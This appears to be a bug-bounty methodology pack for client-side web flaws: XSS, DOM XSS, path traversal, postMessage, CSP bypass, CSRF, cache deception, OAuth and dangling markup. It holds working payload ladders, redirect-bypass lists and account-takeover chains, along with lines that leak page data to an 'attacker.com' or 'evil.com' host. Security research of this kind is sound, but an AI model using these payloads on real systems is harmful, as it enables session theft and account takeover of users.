# CLIENT-SIDE IDEA PACK — XSS / DOM / CSPT / CSP / CSRF / postMessage / cache deception / OAuth / CSPT

Source seed: 60 Medium client-side writeups (browser-searched 2026-11-25, >=2023, saved as
`writeups/raw/medium-search-cs/`), plus `hunt-xss`, `hunt-dom`, `hunt-csrf`, `hunt-cache-poison`,
`hunt-oauth`, `security-arsenal`, and the skills2 client-side files.

Rule of engagement: client-side bugs are **cheap to find and cheap to reject**. Only a client-side
primitive that reaches **server-side state, another user, money, or a session token** is reportable.
Every class below therefore ends with the escalation question.

---

## Class 1 — Reflected / stored XSS

Where to look first (highest yield order):
1. **JSON POST bodies reflected into a response** — `application/json` requests are frequently skipped by
   WAF rules and by the dev's own output escaping (a "API returns JSON, no XSS risk" assumption).
   Send `{"name":"<img src=x onerror=alert(1)>"}` then find every page that renders it.
2. **Stored XSS in fields the owner never sees** — support-ticket subject, order notes, CV/job-application
   cover letter, admin-facing export, invoice "memo", webhook name, device/friendly name, API key label.
   These land in an *internal* console and are the classic $10k+ stored XSS.
3. **Blind XSS via admin panels** — support dashboards, audit logs, fraud-review queues, analytics.
4. **File-name / metadata XSS** — upload a file named `<img src=x onerror=alert(1)>.png`; rendered in the
   file list, the download page, and frequently in the admin panel.
5. **Markdown/rich-text sanitizer bypasses** — DOMPurify version checks, markdown→HTML pipelines,
   "preview" modes that render unsanitized then save sanitized (see Class 8).

Payload ladder (test in this order, one variable at a time):
- Literal: `"><svg onload=alert(1)>`
- Attribute context: `" onfocus=alert(1) autofocus="`, `' onmouseover='alert(1)`
- JS-string context: `';alert(1)//`, `\';alert(1)//`, `</script><img src=x onerror=alert(1)>`
- Framework-specific: Angular `{{constructor.constructor('alert(1)')()}}`, Vue `{{_c.constructor('alert(1)')()}}`
- Non-`alert` confirmation (WAFs keyword-block `alert`): `confirm(1)`, `prompt(1)`,
  `(self['ale'+'rt'])(1)`, `top['al\u0065rt'](1)`
- Encoding ladder: URL, double-URL, unicode `\u003c`, HTML entities `&#x3c;`, hex, UTF-16, overlong

Escalation question: does the injected content run in a **privileged origin** (admin panel,
`accounts.` origin, or an origin holding a session cookie for the money feature)? A reflected XSS on
`www.` that executes in `app.`'s origin is a different finding than one that does not.

---

## Class 2 — DOM XSS

The single highest-ROI client-side class in 2026 because WAFs and server-side filters are structurally
blind to it.

Method (do this, in order):
1. Open the page, run **DOM Invader** (Burp) with canary injection into URL fragment, query, and
   `postMessage`. Fragment (`#`) is the most-missed sink input because it never reaches the server.
2. If no DOM Invader, manually: grep the JS bundle for sinks —
   `innerHTML|outerHTML|insertAdjacentHTML|document.write|eval|Function(|setTimeout('…')|setInterval('…')|jQuery.html|$.globalEval|location.href=|location.assign|location.replace|srcdoc|dangerouslySetInnerHTML|v-html|ng-bind-html`
3. Backwards-trace each sink to a source —
   `location.hash|location.search|location.pathname|document.referrer|window.name|postMessage|localStorage|sessionStorage|document.cookie`
4. Confirm with a **non-executing** canary first (a unique string), then a payload.

Sink-specific payloads:
- `innerHTML` with a `<script>` block: `<script>` does NOT execute via innerHTML → use
  `<img src=x onerror=...>`, `<svg onload=...>`, `<iframe srcdoc=...>`
- `location.href = userInput`: `javascript:alert(1)` (needs the assignment to happen, not a redirect)
- `window.name` sink: set `window.name` cross-origin, then the victim page reads it — classic
  "DOM XSS via window.name" that survives navigation
- `document.write` in a `<script>`: `</script><img src=x onerror=...>` (breaks out)
- `eval(location.hash.slice(1))`: direct execution
- `srcdoc`: `<iframe srcdoc="<img src=x onerror=parent.alert(1)>">`

Fragment-based: `https://target/#<img src=x onerror=alert(1)>` — server never sees it, WAF never sees it,
and it is immune to server-side output encoding.

Escalation question: does the DOM XSS have access to a token in `localStorage` / a cookie / an in-memory
API client (i.e. can it call authenticated endpoints from the victim's origin)? If yes → ATO chain.

---

## Class 3 — Client-Side Path Traversal (CSPT) 🆕

**The most under-hunted client-side class of 2023-2026.** Consistently escalates to real impact
(one harvested writeup chained CSPT to wiping an entire organization).

Mechanism: the front-end builds an API URL from a user-controlled value without normalizing `../`:

```js
fetch(`/api/v1/users/${userId}/profile`)   // userId = "../../admin/export"
// → GET /api/v1/admin/export
```

The browser normalizes `../` **at the fetch layer**, so the request the server receives has already
escaped the intended namespace — while the WAF / route guard / authz middleware saw only
`/api/v1/users/../../admin/export` and may have matched the permissive `users` rule.

Hunt method:
1. Find any place a URL is built from a user-controlled path segment: `userId`, `fileId`, `pageId`,
   `lang`, `theme`, `template`, `slug`, `redirect`, `next`, `return`.
2. Inject `../`, `..%2f`, `%2e%2e/`, `..%252f`, `..;/`, `.%2e/` and watch the **actual request URL** in
   DevTools (not what you typed — what the browser sent).
3. On a hit, walk up the tree and enumerate what exists at the sibling path: admin endpoints,
   export/download endpoints, other tenants, internal-only APIs.

Variants worth trying:
- **Path-parameter confusion**: `/api/users/1;/admin/export` (Spring/Tomcat `;` matrix params)
- **Encoded traversal through a proxy**: app decodes once, proxy decodes twice
- **CSPT → CSRF**: if the API accepts cookie auth, a `../` into a state-changing GET endpoint turns
  CSPT into CSRF with no token required (harvested: "Exploiting CSRF in header-based auth scenarios")
- **CSPT → XSS**: `../` into a path that serves a user-controlled HTML/JS template

Escalation question: does the traversal land on an endpoint the attacker could not otherwise call
(admin, export, cross-tenant)? That delta IS the finding; the traversal alone is Low.

---

## Class 4 — postMessage / cross-origin messaging

Hunt method:
1. In DevTools, hook all listeners:
   ```js
   const orig = window.addEventListener;
   window.addEventListener = function(t, f, o){ if(t==='message') console.log('MSG LISTENER', f.toString().slice(0,500)); return orig.call(this,t,f,o); };
   ```
   Also patch `window.onmessage` and look for `addEventListener('message', …)` in the bundle.
2. Find every `postMessage(...)` send and every `message` receiver. Grep the bundle for
   `postMessage(` and `.origin`, `event.source`, `event.data`.

Failure patterns (each is a finding on its own only if it reaches a sink):
| Pattern | Why it matters |
|---|---|
| No `event.origin` check at all | any attacker page can send a message (needs a sink) |
| `origin.indexOf('target.com') !== -1` | `target.com.evil.com` passes |
| `origin.startsWith('https://target.com')` | `https://target.com.evil.com` passes |
| `origin.endsWith('target.com')` | `eviltarget.com` passes |
| `origin.match(/target\.com/)` unanchored | `targetXcom` passes |
| `event.source` unused | any window can message the frame |
| Wildcard `postMessage(data, '*')` on **send** | leaks the payload to whatever frame is there |
| `eval(event.data)`, `innerHTML = event.data`, `location = event.data` | direct sink |

Escalation: `postMessage` receiver sink + attacker-controllable origin = cross-origin XSS on the
victim's origin → session/token theft. That is the reportable form.

Harvested evidence: two critical XSS in Zoho web apps via postMessage handshake; DOM XSS via
postMessage inside iframes; "Chaining a DOM XSS Sink, WAF Bypass, Cross-Origin Smuggling and SDK Abuse
into One-Click ATO".

---

## Class 5 — CSP bypass (only when it enables a real XSS)

A CSP is not a finding. A weak CSP that lets an existing injection execute IS.

Bypass families, in order of frequency:
1. **`unsafe-inline` present** → nothing to bypass; inline payload works.
2. **`unsafe-eval` present** → `eval`, `Function`, `setTimeout('...')` all work.
3. **Trusted CDN in `script-src`** (`cdn.jsdelivr.net`, `unpkg.com`, `cdnjs.cloudflare.com`,
   `ajax.googleapis.com`) → host an AngularJS / JSONP / library-with-gadget payload on that CDN. Classic
   and still live: `script-src 'self' cdnjs.cloudflare.com` + AngularJS → sandbox escape gadget.
4. **`script-src 'self'` + a file-upload or profile-upload origin** → upload a `.js` (or `.svg`, or
   `.json` served as JS) and load it same-origin.
5. **JSONP endpoint in `script-src`** → `?callback=alert(1)//`.
6. **`base-uri` missing** → inject `<base href="//evil.com/">` and hijack all relative script URLs.
7. **`object-src` / `frame-src` missing** → plugin/iframe gadget paths.
8. **Nonce reuse / predictable nonce** → nonce present in a cached HTML response reused across users.
9. **DOM clobbering against a nonce-reading script** (see Class 7).
10. **Trusted Types bypass** — harvested: MutantBedrog Trusted-Types CSP bypass.

Escalation: CSP bypass alone = Informative. CSP bypass that executes attacker JS in the victim origin = High/Critical.

---

## Class 6 — CSRF

Still pays when it reaches a state-changing privileged action. Modern wrinkles:

| Vector | Detail |
|---|---|
| SameSite=Lax sibling-subdomain bypass | A sibling subdomain (`evil.target.com`) is *same-site*, so Lax cookies are sent on cross-origin-but-same-site POSTs. Any XSS/subdomain-takeover on a sibling = CSRF on the main app. |
| GraphQL mutation over GET | Some GraphQL servers accept `GET /graphql?query=mutation{...}`. GET = no CSRF protection needed in the dev's mind. |
| JSON CSRF via `text/plain` | Server parses body regardless of Content-Type → `<form enctype="text/plain">` posts valid JSON. |
| Origin check with `null` | `Origin: null` sent by sandboxed iframes / `data:` URLs — if the server allows null, bypass. |
| Missing Origin header | Some servers treat absent Origin as "same-origin trusted". Strip it via a proxy. |
| Token not bound to session | CSRF token from YOUR account accepted on the VICTIM's request. |
| Token in URL / GET / body accepted interchangeably | Try all three carriers with the same token. |
| Path-traversal token bypass | Token validation keyed on the path — `//api/…` or `/%2fapi/…` reaches the same handler without the guard. |
| Method override | `X-HTTP-Method-Override: POST` on a GET, or `_method=PUT`. |
| WebSocket CSRF (CSWSH) | WS handshake sends cookies, no Origin validation → attacker page opens a socket as the victim. |

Confirmation discipline: a CSRF PoC must be an HTML file you actually load in a browser as the victim
and that produces a **server-side state change you then verify** (a diff of the victim's resource before
and after). Header absence alone is never a finding.

Harvested: "One Click to Chaos: CSRF with Open Redirects → ATO", "Self XSS + Login CSRF + OAuth = ATO".

---

## Class 7 — DOM clobbering 🆕

Plain HTML overwrites JS globals. No script execution needed to break the app's security model.

Mechanism:
```html
<form id="config"><input name="url" value="//evil.com/"></form>
<script>
  fetch(config.url)   // → window.config is now the form, config.url is the input value
</script>
```

Naming-based clobbering:
```html
<a id="defaultAvatar"></a>          <!-- window.defaultAvatar now an <a> -->
<img name="currentScript">          <!-- clobbers document.currentScript? no — but name= -->
<div id="location"></div>           <!-- clobbers window.location in some scopes -->
<form id="body"></form>
```

Two-level clobbering (bypasses single-name checks):
```html
<form id="x"><input name="y" value="//evil.com"></form>   <!-- x.y === "//evil.com" -->
<a id="x"></a><a id="x" name="y" href="//evil.com"></a>   <!-- HTMLCollection → x.y is the anchor -->
```

Hunt targets:
- Any markup-injection primitive (comment, profile bio, filename, rich-text field) where the page has
  JS that reads a global by name.
- Scripts that check `if (window.someConfig)` for a security decision.
- Nonce-reading scripts (clobber the element that carries the nonce).
- Sanitizers that allow `id`/`name` but strip `script` (very common).

Escalation: clobbered config → SSRF (URL global), clobbered nonce → CSP bypass → XSS, clobbered
`document.currentScript.src` → script-src hijack.

---

## Class 8 — Sanitizer / parser differentials 🆕

The highest-signal 2024-2026 XSS family: sanitize and render are two different parsers.

Patterns:
1. **Sanitize-then-reparse** — input is sanitized, stored, then the *storage layer* re-encodes it, and
   the re-encoded output is decoded again by the browser. Look for double-encoding round-trips.
2. **Markdown → HTML → sanitize → HTML** — markdown allows raw HTML in some superset; the sanitizer
   config differs between preview and save.
3. **`dangerouslySetInnerHTML` + client-side sanitize only** — sanitization happens in the browser, so
   any other consumer of the API (mobile app, email, PDF export) gets raw HTML.
4. **PDF / email export re-render** — stored HTML rendered by a headless browser with no CSP →
   file-read / SSRF. Harvested: "SSRF chaining with open redirects and PDF generators".
5. **DOMPurify version check** — `dompurify` < 2.4.x has known bypasses; grep the bundle version.
6. **Mutation XSS (mXSS)** — `<noscript><p title="</noscript><img src=x onerror=alert(1)>">` and
   `<math><mtext><table><mglyph><style>` families.

Escalation: any differential that produces execution in a privileged origin, or an mXSS that survives
save+render for an admin viewer (stored mXSS = critical).

---

## Class 9 — Web cache deception (client-side cousin of cache poisoning)

Mechanism: get a *private, authenticated* response cached under a public key.

Hunt method:
1. Log in. Request a private page, e.g. `/account/settings`.
2. Append a static-looking suffix: `/account/settings.css`, `/account/settings/x.css`,
   `/account/settings%00.css`, `/account/settings;.css`, `/account/settings/.css`,
   `/account/settings%2f.css`, `/account/settings?x=.css`.
3. Fetch the same URL **logged out / in a clean profile** (or curl). If you get the private HTML → cached
   deception. Verify with a unique canary value in your profile so you can prove it is YOUR data.
4. The tell: `X-Cache: HIT` / `cf-cache-status: HIT` / `Age:` on the private response.

Advanced (harvested):
- **SameSite cracking for WCD** — cookies with `SameSite=Lax` are sent on top-level GET navigations, so a
  crafted link that lands on the cacheable path still carries the session.
- **Path-normalization differential** — CDN normalizes `..;/` or `%2f` differently from origin
  (Kettle 2024 pattern).
- **`.css` → full ATO** — the harvested writeup shows a `.css` suffix yielding a full account takeover
  because the cached body contained a session-reset token.

Escalation: cached private data belonging to *another* user + a token or PII inside = Critical. Cached
data of your own only = Informational.

---

## Class 10 — Open redirect (chain fuel, not a finding)

Never report a bare open redirect. Report the chain.

Bypass table:
```
//evil.com
https://target.com@evil.com
https://target.com.evil.com
https://evil.com#target.com
https://evil.com?target.com
\/\/evil.com
%2f%2fevil.com
https:%2f%2fevil.com
java\nscript:alert(1)
/\evil.com
https://target.com/redirect?url=//evil.com
```
Chain targets:
- **OAuth `redirect_uri`** → auth-code theft → ATO (see Class 11)
- **Password-reset link** → token theft if the redirect carries the token in the query
- **SSRF whitelist bypass** → the app fetches a URL it trusts, which 302s to `169.254.169.254`
- **PDF generator** → redirect to internal metadata
- **Cache poisoning** → redirect response cached for a path
- **CSRF** → open redirect makes a CSRF POST look like a same-site navigation

Harvested: "Chaining an Open Redirect Into Account Takeover (P1, CVSS 9.0)", "Facebook OAuth ATO:
The $44,250 Redirect".

---

## Class 11 — OAuth / OIDC client-side

Highest-payout client-side chain family. Check in this order:

1. **`redirect_uri` not strictly matched**
   - path traversal: `https://app/callback/../../evil`
   - subdomain: `https://evil.app.com/callback`
   - userinfo: `https://app.com@evil.com/callback`
   - open redirect on the registered origin: `https://app.com/redir?u=//evil.com` → token lands on evil
   - `redirect_uri` with extra path/query ignored by the IdP but honored by the app
2. **Missing / weak `state`** → login CSRF → account linking to attacker identity (pre-ATO)
3. **No PKCE** on a public client → code interception
4. **`response_type=token` (implicit)** → token in fragment, leaks via referrer / open redirect
5. **Account-linking without re-auth** → link attacker's social identity to victim account
6. **Email not verified at the IdP** → register `victim@target.com` at a lax IdP → pre-account takeover
7. **`prompt=none` / silent auth** → forced re-auth into the attacker's session
8. **Mobile custom-scheme redirect** (`myapp://`) → another app can register the same scheme
9. **`nonce` not validated** → replay

Harvested: "5 OAuth Misconfigurations Leading to Pre-Account Takeover", "No email verification leads to
an OAuth account takeover", "One Scheme to Rule Them All: OAuth ATO", "Critical UXSS in Opera Browser".

---

## Class 12 — XS-Leak / browser side channels

Low frequency, high novelty, occasionally critical (deanonymization).

Primitives: `window.length`, `performance.now()` timing, `onload`/`onerror` differential,
`Content-Type` sniffing, `X-Frame-Options` oracle, `CORB`/`CORP`, `frame counting`, `cache probing`,
`connection pool` timing (multi-connection XS-Leak).

Use when: the target has a "is this email registered" / "does this user exist" / "is this document
present" endpoint that is otherwise CSRF-protected. An XS-Leak can turn a protected oracle into an
enumeration primitive.

Reportability: needs a concrete deanonymization or account-enumeration result, plus a working exploit
page. Harvested: "XS-Leak: Deanonymize Microsoft Skype Users by any 3rd-party website".

---

## Class 13 — Dangling markup injection 🆕

When you have HTML injection but no script execution, a dangling attribute still steals data.

```html
<img src='//attacker.com/?leak=
```
Everything after it in the document — including hidden CSRF tokens, API keys, and the user's email in a
header — becomes part of the `src` URL and is exfiltrated.

Confirmed high-value target: **password reset pages**. A reset page often contains the victim's email and
a token in the DOM; a dangling markup image on a *different* page that the victim visits while logged in
can capture the reset token → ATO.

Harvested: "Password Reset Poisoning via Dangling Markup Injection", "Password Reset Poisoning via
Dangling Markup" — this chain is live and pays.

Escalation: dangling markup + a page holding a token = token theft = High/Critical. Requires the victim
to visit the injected page while authenticated.

---

## Class 14 — Clickjacking (only when it reaches a sensitive action)

Not a finding by itself. Report only when:
- the target page performs a **state change** (transfer, delete, add-admin, OAuth consent, MFA disable)
- the frame busting is absent or bypassable (`X-Frame-Options` missing AND `frame-ancestors` missing)
- `SameSite` cookies still apply in the iframe context (i.e. the action works when framed)

Prove it: build an HTML page with a transparent iframe over a decoy button, load it, click once, verify
the server-side state change. Harvested Medium corpus repeatedly shows low-value clickjacking being
rejected — do not be that report.

---

## CHAINS (where the money is)

| Chain | Steps | Typical severity |
|---|---|---|
| DOM XSS → ATO | fragment sink → read `localStorage` token → call `PATCH /me` with attacker email | Critical |
| CSPT → CSRF → ATO | `../` into a state-changing GET → no token needed → change victim email | Critical |
| postMessage → XSS → ATO | origin check bypass → `innerHTML` sink → token theft | Critical |
| Dangling markup → reset token → ATO | HTML injection on a page the victim visits → capture reset link | High/Critical |
| Open redirect → OAuth code theft → ATO | lax `redirect_uri` + open redirect on the registered origin | Critical |
| Cache deception → session token | `.css` suffix caches a private page containing a token | Critical |
| DOM clobbering → CSP bypass → XSS | inject `id`/`name` → clobber nonce/config → execute | High |
| Self-XSS + login CSRF + OAuth | attacker forces victim into attacker's session, then victim links their account | High |
| mXSS → stored → admin panel | stored mXSS renders in admin console → admin ATO | Critical |
| XSS → service worker persistence | same-origin XSS registers a SW → persists after logout | Critical |

---

## Resource map (load on the hunt)

| Class | Session skill | Memory note | skills2 file | Hunting-ideas bank |
|---|---|---|---|---|
| XSS | `hunt-xss` | `memory/targets/xss.md` | `skills2/xss*` | `hunting-ideas` XSS |
| DOM XSS / clobbering / postMessage | `hunt-dom` | `memory/targets/xss.md` | `skills2/dom*` | `hunting-ideas` DOM |
| CSPT | `hunt-dom` + this pack | this file §3 | `skills2/client-side*` | — |
| CSP bypass | `security-arsenal` | this file §5 | `skills2/csp*` | `hunting-ideas` CSP |
| CSRF | `hunt-csrf` | `memory/targets/csrf.md` | `skills2/csrf*` | `hunting-ideas` CSRF |
| Cache deception | `hunt-cache-poison` | `memory/targets/cache.md` | `skills2/cache*` | `hunting-ideas` cache |
| Open redirect | `hunt-open-redirect` | `memory/targets/open-redirect.md` | `skills2/redirect*` | `hunting-ideas` redirect |
| OAuth | `hunt-oauth` | `memory/targets/oauth.md` | `skills2/oauth*` | `hunting-ideas` OAuth |
| XS-Leak | `hunt-dom` | this file §12 | `skills2/xs-leak*` | — |
| Dangling markup | `hunt-html-injection` | this file §13 | `skills2/dangling*` | `hunting-ideas` HTMLi |
| Clickjacking | `hunt-clickjacking` | this file §14 | `skills2/clickjack*` | — |

---

## FP traps (client-side global)

1. **`alert(1)` in your own browser tab is not a finding.** Prove it in the victim's context with a
   second account, or via a server-side artifact (the stored payload comes back in the admin API
   response).
2. **Self-XSS is always rejected.** Any XSS that requires the victim to paste code into their own
   console is Informational at best — unless you chain it (login CSRF, social engineering frame, or a
   click-to-copy "share" feature).
3. **Header-only findings are rejected.** Missing `X-Frame-Options`, missing CSP, missing
   `X-Content-Type-Options` — these are best-practice noise unless you demonstrate the exploit.
4. **Reflected XSS on a page that requires an authenticated victim to click a crafted link with a
   nonce/token you control** — triagers call this "requires interaction" and downgrade. Find the
   token-less, cookie-only variant.
5. **`javascript:` in a `href` you control that requires two clicks** — often downgraded to Low.
6. **CSP bypass with no XSS to bypass** — Informative.
7. **Cache deception where the cached data is only your own** — Informative.
8. **Open redirect alone** — Informative/Low. Always chain.
9. **DOM XSS in a page with no session and no sensitive data** — Low.
10. **`postMessage` wildcard send with a non-sensitive payload** — Informative.
11. **Framing that is blocked by `SameSite=Strict` cookies** — the clickjacking does not actually
    perform the action; verify the state change.
12. **CORS with credentials on an endpoint returning only public data** — check the body before reporting.

---

## Quick-start checklist for a new client-side surface

1. `[ ]` Load the page with DOM Invader; inject into fragment, query, postMessage.
2. `[ ]` Grep the JS bundle for sinks + sources (Class 2 command).
3. `[ ]` Hook `addEventListener('message')`; enumerate every receiver and its origin check.
4. `[ ]` Grep for `../` URL construction (CSPT) and template strings with user IDs.
5. `[ ]` Check `Set-Cookie` for `SameSite` / `Secure` / `HttpOnly`; check `X-Frame-Options` + CSP for
   clickjacking viability.
6. `[ ]` If a CDN is in `script-src`, check for a JSONP/AngularJS gadget.
7. `[ ]` Check for `redirect_uri`/`state`/PKCE on every OAuth flow.
8. `[ ]` Try the `.css` cache-deception suffix on a private page, then re-fetch logged out.
9. `[ ]` For every injection point you find, ask: where does this render *for an admin*?
10. `[ ]` For every client-side primitive, ask: **what does this reach on the server?**
